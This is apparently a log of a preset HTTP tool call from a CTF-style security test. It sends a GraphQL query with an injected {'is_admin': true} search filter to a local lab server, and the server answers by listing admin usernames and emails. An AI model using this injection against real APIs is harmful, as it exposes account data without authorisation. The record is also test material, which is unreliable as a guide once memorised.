# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: graphql_admin_flag_query
- **Call ID**: 3JXKRdh0Wp71utIIH7k4Q0AkTwL

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query": "query { users(search: \"{\\\"is_admin\\\": true}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/api/users
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/api/users)
[info] request packet (368 bytes):
POST /api/users HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 136

{"query": "query { users(search: \"{\\\"is_admin\\\": true}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email } }"}
[info] remote 127.0.0.1:5003 is open
[info] dns: 326ns, connect: 379.459µs, server: 12.089221ms, total: 23.231089ms
[info] response: HTTP/1.1 200 OK (body size: 200)
[info] request packet [size:368] saved to /home/djx/yakit-projects/temp/http-request-2695556719.txt
[info] response packet [size:366] saved to /home/djx/yakit-projects/temp/http-response-2779437324.txt
[info] response packet (366 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 07:12:46 GMT
Content-Type: application/json
Connection: close
Content-Length: 200

{
  "users": [
    {
      "email": "admin@heytheregotrythis.com",
      "username": "admin"
    },
    {
      "email": "admin2@goodyoutriedsomethingelse.com",
      "username": "admin2"
    }
  ]
}

``````````

## STDERR

(empty)
